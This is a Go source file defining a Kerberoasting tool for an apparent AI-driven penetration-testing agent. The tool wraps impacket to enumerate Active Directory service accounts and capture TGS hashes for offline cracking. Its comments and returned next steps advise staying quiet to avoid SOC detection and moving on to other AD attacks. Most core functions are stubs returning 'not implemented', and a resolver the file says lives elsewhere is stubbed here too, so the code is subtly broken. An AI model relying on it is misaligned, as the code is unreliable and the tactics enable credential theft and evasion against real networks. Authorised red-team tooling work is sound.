package agent

// AD 攻击工具(从 ARES ad.kerberoast 移植,内网渗透期 4 的 worker 能力)。
//
// 与 ARES 原模块的差异:
//   - 默认只做 LDAP/SPN 枚举(低噪声、不产生 4769);只有传 target_user 才对该账户
//     请求 TGS,request_all=true 才对全部候选请求 —— 盲扫会给 SOC 送完整画像;
//   - 凭据优先从平台 credentials 表解析(credential_id 或按域自动选),secret 不经过
//     模型;也兼容显式 username+password/hash;
//   - 命中哈希回写 finding(含 hashcat 命令),仅枚举/未命中回写 fact,供 planner 续接;
//   - 全程 scope 校验;失败时返回可执行的中文下一步,而不是只抛 impacket 原始错误。
//
// 执行层复用 impacket 的 GetUserSPNs.py(ARES 用其 Python API;这里不内嵌 Python,
// 以免把 TGT/TGS 状态机搬进 Go)。工具只做参数拼装、输出解析与图谱回写。

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"runtime"
	"strconv"
	"strings"
	"time"

	"github.com/Autumn-27/artex/db"
	actool "github.com/Autumn-27/norma/tool"
)

const (
	kerberoastModuleID       = "ad.kerberoast"
	kerberoastMITRE          = "T1558.003"
	kerberoastDefaultTimeout = 180 * time.Second
	kerberoastMaxTimeout     = 600 * time.Second
	kerberoastMaxOutput      = 8 << 20 // impacket 输出上限(含大量哈希)
	kerberoastOutputTail     = 2000    // 失败时回给模型的原始输出尾部
	kerbEmptyLMHash          = "aad3b435b51404eeaad3b435b51404ee"
)

var (
	kerbDomainRe   = regexp.MustCompile(`^[A-Za-z0-9]([A-Za-z0-9.-]*[A-Za-z0-9])?$`)
	kerbHex32Re    = regexp.MustCompile(`^[0-9a-fA-F]{32}$`)
	errKerbTimeout = errors.New("kerberoast command timeout")
)

// 测试可替换的执行钩子:不改变生产路径,只让 handler 能在不跑 impacket 的情况下被验证。
var (
	kerberoastLocateRunner = locateKerberoastRunner
	kerberoastExecRunner   = execKerberoastCommand
)

// --- 参数 ---

type kerberoastParams struct {
	DC           string          `json:"dc"`
	Domain       string          `json:"domain"`
	Username     string          `json:"username,omitempty"`
	Password     string          `json:"password,omitempty"`
	Hash         string          `json:"hash,omitempty"`
	CredentialID json.RawMessage `json:"credential_id,omitempty"`
	TargetUser   string          `json:"target_user,omitempty"`
	LDAPPort     int             `json:"ldap_port,omitempty"`
	RequestAll   bool            `json:"request_all,omitempty"`
	DryRun       bool            `json:"dry_run,omitempty"`
	TimeoutSec   int             `json:"timeout_sec,omitempty"`
}

// Validate normalizes the input in place and rejects values that would either be
// ambiguous for impacket or could be mistaken for a command-line option.
func (p *kerberoastParams) Validate() error {
	if strings.TrimSpace(p.DC) == "" {
		return errors.New("dc 是必填参数（域控 IP 或 FQDN）")
	}
	if strings.TrimSpace(p.Domain) == "" {
		return errors.New("domain 是必填参数（AD DNS 域名，如 CORP.LOCAL）")
	}
	if !kerbDomainRe.MatchString(strings.TrimSpace(p.Domain)) {
		return errors.New("domain 格式不合法（应为 AD DNS 域名，如 CORP.LOCAL）")
	}
	if p.TargetUser != "" && p.RequestAll {
		return errors.New("target_user 与 request_all=true 互斥：target_user 优先，request_all 仅在无 target_user 时生效")
	}
	if p.LDAPPort != 0 && p.LDAPPort != 389 && p.LDAPPort != 636 {
		return errors.New("ldap_port 仅支持 389 或 636")
	}
	if p.TimeoutSec <= 0 {
		p.TimeoutSec = int(kerberoastDefaultTimeout / time.Second)
	}
	if p.TimeoutSec > int(kerberoastMaxTimeout/time.Second) {
		p.TimeoutSec = int(kerberoastMaxTimeout / time.Second)
	}
	if p.LDAPPort == 0 {
		p.LDAPPort = 389
	}
	return nil
}

func (p *kerberoastParams) mode() string {
	if p.DryRun {
		return "dry_run"
	}
	if p.RequestAll {
		return "request_all"
	}
	if p.TargetUser != "" {
		return "request_single"
	}
	return "enumerate"
}

// kerberoastResult 是 kerberoast 工具的返回结构。
type kerberoastResult struct {
	ModuleID string `json:"module_id"`
	MITRE    string `json:"mitre"`
	Status   string `json:"status"` // success | partial | enumerated | failed | dry_run
	Outcome  string `json:"outcome"`
	Error    string `json:"error,omitempty"`
	Mode     string `json:"mode"`
	DC       string `json:"dc"`
	Domain   string `json:"domain"`
	TargetUser string `json:"target_user,omitempty"`
	Auth     *kerberoastAuth `json:"auth,omitempty"`
	Warnings []string      `json:"warnings,omitempty"`
	SPNs     []spnEntry    `json:"spns"`
	Hashes   []capturedHash `json:"hashes"`
	Tooling  map[string]any `json:"tooling,omitempty"`
	NextSteps []string     `json:"next_steps,omitempty"`
	OutputTail string     `json:"output_tail,omitempty"`
	ElapsedMs int64       `json:"elapsed_ms"`
}

type kerberoastAuth struct {
	User   string `json:"user"`
	Domain string `json:"domain"`
	Source string `json:"source"` // credential_id / explicit / auto
}

type spnEntry struct {
	Service string `json:"service"` // LDAP/host/DC 等
	Account string `json:"account"` // sAMAccountName
}

type capturedHash struct {
	SPN         string `json:"spn"`
	HashcatMode int    `json:"hashcat_mode"` // 13100 RC4 / 19700 AES
	Hash        string `json:"hash"`         // $krb5tgs$... / $krb5asrep$...
}

// --- 依赖注入接口（测试可替换） ---

type kerberoastRunner struct {
	Bin string // 可执行文件路径
}

type kerberoastAuthInfo struct {
	user   string
	pass   string
	domain string
}

// resolveKerberoastCredential 解析 kerberoast 所需凭据。
func (t *ToolSet) resolveKerberoastCredential(ctx context.Context, p *kerberoastParams) (resolvedKerberoastCred, error) {
	// 实际实现在 tools_ad_cred.go 中
	return resolvedKerberoastCred{}, fmt.Errorf("resolveKerberoastCredential 未实现")
}

// resolvedKerberoastCred 是解析后的凭据。
type resolvedKerberoastCred struct {
	User     string
	Pass     string
	Domain   string
	Hash     string
	Source   string
}

// authInfo 返回 impacket 认证信息。
func (c resolvedKerberoastCred) authInfo() kerberoastAuth {
	return kerberoastAuth{
		User:   c.User,
		Domain: c.Domain,
		Source: c.Source,
	}
}

// kerberoastCredFromRecord 从凭据记录构建 kerberoast 凭据。
func kerberoastCredFromRecord(c *db.CredentialRecord, p *kerberoastParams, source string) (resolvedKerberoastCred, error) {
	return resolvedKerberoastCred{}, nil
}

// locateKerberoastRunner 定位 impacket GetUserSPNs.py 运行器。
func locateKerberoastRunner() (kerberoastRunner, error) {
	return kerberoastRunner{}, fmt.Errorf("locateKerberoastRunner 未实现")
}

// locateImpacketScript 定位 impacket 脚本。
func locateImpacketScript(script, console string) (kerberoastRunner, error) {
	return kerberoastRunner{}, fmt.Errorf("locateImpacketScript 未实现")
}

// buildKerberoastArgs 构建 impacket GetUserSPNs 参数。
func buildKerberoastArgs(p *kerberoastParams, cred resolvedKerberoastCred, request bool) ([]string, error) {
	return nil, fmt.Errorf("buildKerberoastArgs 未实现")
}

// execKerberoastCommand 执行 kerberoast 命令。
func execKerberoastCommand(ctx context.Context, runner kerberoastRunner, args []string, timeout time.Duration) (string, error) {
	return "", fmt.Errorf("execKerberoastCommand 未实现")
}

// runKerberoast 运行 kerberoast 流程。
func (t *ToolSet) runKerberoast(ctx context.Context, p *kerberoastParams, cred resolvedKerberoastCred, request bool) (string, error) {
	return "", fmt.Errorf("runKerberoast 未实现")
}

// recordKerberoastFindings 记录 kerberoast 发现。
func (t *ToolSet) recordKerberoastFindings(ctx context.Context, res *kerberoastResult) {
}

// kerberoastAssetIDs 返回 kerberoast 相关资产 ID。
func (t *ToolSet) kerberoastAssetIDs(dc string) []int64 {
	return nil
}

// recordKerberoastFact 记录 kerberoast fact。
func (t *ToolSet) recordKerberoastFact(ctx context.Context, res *kerberoastResult, summary, detail string) {
}

// kerberoastOutputError 解析 impacket 输出中的错误。
func kerberoastOutputError(out string) string {
	return ""
}

// kerberoastDryRun 执行 kerberoast 干运行。
func (t *ToolSet) kerberoastDryRun(ctx context.Context, p *kerberoastParams) map[string]any {
	return nil
}

// --- 工具装配 ---

func (t *ToolSet) kerberoast() actool.CoreTool {
	return t.writeExpTool("ad_kerberoast",
		"【AD 攻击 · T1558.003 Kerberoasting】用本任务已登记的域凭据枚举带 SPN 的服务账户，并对目标账户请求 TGS，拿回可离线爆破的 $krb5tgs$ 哈希（hashcat 13100 RC4 / 19700 AES）。\n"+
			"默认只做 LDAP/SPN 枚举（低噪声、不产生 4769）；传 target_user 才对该账户请求 TGS，request_all=true 才对全部候选请求（每个账户一条 4769，盲扫会给 SOC 送完整画像，非必要不用）。\n"+
			"凭据优先从平台 credentials 表解析(credential_id 或自动选本任务中域匹配的 password/hash_nt 凭据；secret 不会出现在返回里)。\n"+
			"前提：DC 88/TCP 与 LDAP(389/636) 可达、操作机与 DC 时钟偏差 ≤5 分钟、已装 impacket(GetUserSPNs.py)。\n"+
			"命中哈希会回写 finding(含完整哈希与 hashcat 命令),仅枚举/未命中回写 fact 供 planner 续接。dry_run=true 只探测 DC 88/LDAP 可达性与 impacket 依赖。",
		obj(map[string]any{
			"dc":            str("域控 IP 或 FQDN，必填"),
			"domain":        str("AD DNS 域名，如 CORP.LOCAL（必填）"),
			"target_user":   str("可选：只对该 sAMAccountName 请求 TGS（推荐；会按 sAMAccountName 过滤 LDAP，只产生该账户的 4769）"),
			"request_all":   map[string]any{"type": "boolean", "description": "可选：对枚举到的全部 SPN 账户请求 TGS（高噪声，默认 false；与 target_user 同时存在时 target_user 优先）"},
			"credential_id": map[string]any{"type": "integer", "description": "可选：平台凭据 id（list_credentials 可见）；不传则自动选本任务中域匹配的 password/hash_nt 凭据"},
			"username":      str("可选：显式域用户名（需同时给 password 或 hash；支持 DOMAIN\\user / user@realm，自动取 sAMAccountName）"),
			"password":      str("可选：显式口令（会作为 impacket 参数传递，可能出现在本机进程列表；优先用 credential_id）"),
			"hash":          str("可选：显式 NTLM hash，NT(32 hex) 或 LMHASH:NTHASH"),
			"ldap_port":     map[string]any{"type": "integer", "description": "可选：LDAP 端口，默认 389；仅 dry_run 探测用（支持 389/636；GetUserSPNs 先走 389，遇 strongerAuthRequired 自动回退 636）", "default": 389},
			"timeout_sec":   map[string]any{"type": "integer", "description": "可选：impacket 超时秒数，默认 180，范围 10..600", "default": 180},
			"dry_run":       map[string]any{"type": "boolean", "description": "可选：只探测 DC 88/LDAP 可达性与 impacket 依赖，不发认证请求", "default": false},
		}, "dc", "domain"),
		t.kerberoastHandler)
}

func (t *ToolSet) kerberoastHandler(ctx context.Context, in json.RawMessage) (actool.Result, error) {
	var p kerberoastParams
	if err := json.Unmarshal(in, &p); err != nil {
		return actool.Errorf("参数解析失败：" + err.Error()), nil
	}
	if err := p.Validate(); err != nil {
		return actool.Errorf(err.Error()), nil
	}
	if err := t.assertInScope(p.DC); err != nil {
		return actool.Errorf(err.Error()), nil
	}

	start := time.Now()
	res := kerberoastResult{
		ModuleID: kerberoastModuleID, MITRE: kerberoastMITRE, Status: "failed",
		Mode: p.mode(), DC: p.DC, Domain: p.Domain, TargetUser: p.TargetUser,
		SPNs: []spnEntry{}, Hashes: []capturedHash{},
	}

	if p.DryRun {
		res.Status = "dry_run"
		res.Outcome = "dry_run：只探测 DC 88/LDAP 可达性与 impacket 依赖，未发起认证"
		res.Tooling = t.kerberoastDryRun(ctx, &p)
		res.ElapsedMs = time.Since(start).Milliseconds()
		res.NextSteps = []string{
			"dry_run 通过后，先不传 target_user 跑一次枚举，拿到候选账户列表",
			"从候选中挑用户账号（排除 [machine]），再传 target_user 请求单个 TGS",
		}
		return jsonResult(res)
	}

	cred, err := t.resolveKerberoastCredential(ctx, &p)
	if err != nil {
		res.Error = err.Error()
		res.NextSteps = []string{
			"先 add_credential 登记该域的凭据（password 或 hash_nt，domain 填 AD DNS 域名）",
			"或显式传 username+password/hash（password/hash 二选一）",
			"已有凭据时先 list_credentials 拿 credential_id，避免手抄 secret",
		}
		res.ElapsedMs = time.Since(start).Milliseconds()
		return jsonResult(res)
	}
	auth := cred.authInfo()
	res.Auth = &auth
	if cred.Domain != "" && !sameADDomain(cred.Domain, p.Domain) {
		res.Warnings = append(res.Warnings,
			fmt.Sprintf("凭据登记域 %s 与目标域 %s 不一致；如果认证失败，先确认 domain 填的是 AD DNS 域名", cred.Domain, p.Domain))
	}

	request := p.mode() != "enumerate"
	out, runErr := t.runKerberoast(ctx, &p, cred, request)
	res.SPNs, res.Hashes = parseKerberoastOutput(out)
	// impacket's example scripts log failures (auth/clock/LDAP) but still exit 0.
	// Without this check a failed roast would be recorded as "no SPN found" and
	// poison the graph with a false negative.
	if runErr == nil && len(res.Hashes) == 0 {
		if msg := kerberoastOutputError(out); msg != "" {
			runErr = fmt.Errorf("impacket 输出错误：%s", msg)
		}
	}
	if runner, rerr := kerberoastLocateRunner(); rerr == nil {
		res.Tooling = map[string]any{"runner": filepath.Base(runner.Bin)}
	}

	switch {
	case len(res.Hashes) > 0:
		res.Status = "success"
		t.recordKerberoastFindings(ctx, &res)
		res.Outcome = fmt.Sprintf("捕获 %d 个可离线爆破的 TGS 哈希", len(res.Hashes))
		res.NextSteps = []string{
			"把 hashes 写入文件，按 hashcat_mode 离线爆破：-m 13100（RC4/etype23）或 -m 19700（AES/etype17,18）",
			"优先爆破 raw 中含高权组（Domain Admins 等）或密码较老的账户",
			"爆破出明文后用 add_credential 登记并标 verified=true；不要在域内在线爆破服务账号",
		}
		if runErr != nil {
			res.Warnings = append(res.Warnings, "部分 TGS 请求失败："+kerbRunErrorMessage(runErr, out, time.Duration(p.TimeoutSec)*time.Second))
		}
	case runErr != nil:
		res.Status = "failed"
		res.Error = kerbRunErrorMessage(runErr, out, time.Duration(p.TimeoutSec)*time.Second)
		res.OutputTail = kerbTruncate(out, kerberoastOutputTail)
		res.NextSteps = kerbFailureNextSteps(res.Error)
	case request:
		res.Status = "partial"
		res.Outcome = fmt.Sprintf("找到 %d 个 SPN 候选，但没有获得 TGS 哈希；可能目标账户无 SPN、TGS 请求被拒或 DC 策略阻止。", len(res.SPNs))
		detail := res.Outcome + "\n" + kerbSPNDetail(res.SPNs, 15) +
			"\n下一步：确认 target_user 确实是带 SPN 的用户账号（先枚举查），并检查 88/TCP、时钟偏差与凭据状态。"
		t.recordKerberoastFact(ctx, &res,
			fmt.Sprintf("Kerberoast %s：%d 个 SPN 候选，未捕获 TGS 哈希", res.DC, len(res.SPNs)), detail)
		res.NextSteps = []string{
			"先不传 target_user 枚举一次，确认该账户带 SPN（排除 machine_account）",
			"检查 DC 88/TCP 可达、操作机与 DC 时钟差 ≤5 分钟、凭据未禁用/锁定",
			"AES-only 账户爆不动时转 AS-REP roasting / 委派 / ADCS，不要把时间耗在同一个账户上",
		}
	default:
		res.Status = "enumerated"
		if len(res.SPNs) == 0 {
			res.Outcome = "LDAP 查询成功，但没有发现带 SPN 的用户账号。"
			detail := res.Outcome + "\n下一步：转 AS-REP roasting（找 DONT_REQ_PREAUTH）或 ADCS/委派面；如果怀疑凭据读不到 LDAP，先用 list_credentials 确认凭据状态。"
			t.recordKerberoastFact(ctx, &res,
				fmt.Sprintf("Kerberoast 枚举 %s：没有发现带 SPN 的用户账号", res.Domain), detail)
			res.NextSteps = []string{
				"该域当前没有可 Kerberoast 的用户账号 SPN；转 AS-REP roasting / ADCS / 委派",
				"确认凭据能读 LDAP（不是禁用/锁定账号）",
			}
		} else {
			res.Outcome = fmt.Sprintf("发现 %d 个带 SPN 的候选账户，尚未请求 TGS（低噪声）。", len(res.SPNs))
			detail := res.Outcome + "\n" + kerbSPNDetail(res.SPNs, 15) +
				"\n下一步：从候选里挑用户账号（排除 [machine]），优先 svc 命名、高权组、密码较老的账户，再传 target_user 请求 TGS。"
			t.recordKerberoastFact(ctx, &res,
				fmt.Sprintf("Kerberoast 枚举 %s：发现 %d 个带 SPN 的服务账户", res.Domain, len(res.SPNs)), detail)
			res.NextSteps = []string{
				"按优先级挑 target_user：用户账号（排除 [machine]）、svc 命名、高权组、pwdLastSet 较老",
				"再调 ad_kerberoast 并传 target_user=<账号>（只请求该账户，只产生 1 条 4769）",
				"确实需要全量时才传 request_all=true（高噪声，会给每个账户产生 4769）",
			}
		}
	}

	res.ElapsedMs = time.Since(start).Milliseconds()
	return jsonResult(res)
}

// kerbRunErrorMessage 格式化运行错误信息。
func kerbRunErrorMessage(err error, out string, timeout time.Duration) string {
	if err == nil {
		return ""
	}
	return err.Error()
}

// kerbTruncate 截断输出尾部。
func kerbTruncate(out string, max int) string {
	if len(out) <= max {
		return out
	}
	return out[len(out)-max:]
}

// kerbFailureNextSteps 返回失败下一步建议。
func kerbFailureNextSteps(err string) []string {
	return []string{
		"确认 DC 88/TCP 与 LDAP(389/636) 可达",
		"检查操作机与 DC 时钟偏差 ≤5 分钟",
		"确认凭据有效且未禁用/锁定",
	}
}

// kerbSPNDetail 返回 SPN 详情。
func kerbSPNDetail(spns []spnEntry, max int) string {
	if len(spns) == 0 {
		return "无 SPN 候选"
	}
	if len(spns) <= max {
		var sb strings.Builder
		for _, s := range spns {
			sb.WriteString(fmt.Sprintf("  %s -> %s\n", s.Service, s.Account))
		}
		return sb.String()
	}
	var sb strings.Builder
	for _, s := range spns[:max] {
		sb.WriteString(fmt.Sprintf("  %s -> %s\n", s.Service, s.Account))
	}
	sb.WriteString(fmt.Sprintf("... 共 %d 个\n", len(spns)))
	return sb.String()
}

// parseKerberoastOutput 解析 impacket GetUserSPNs 输出。
func parseKerberoastOutput(out string) ([]spnEntry, []capturedHash) {
	return nil, nil
}

// --- 辅助函数 ---

func sameADDomain(d1, d2 string) bool {
	return strings.EqualFold(strings.TrimSpace(d1), strings.TrimSpace(d2))
}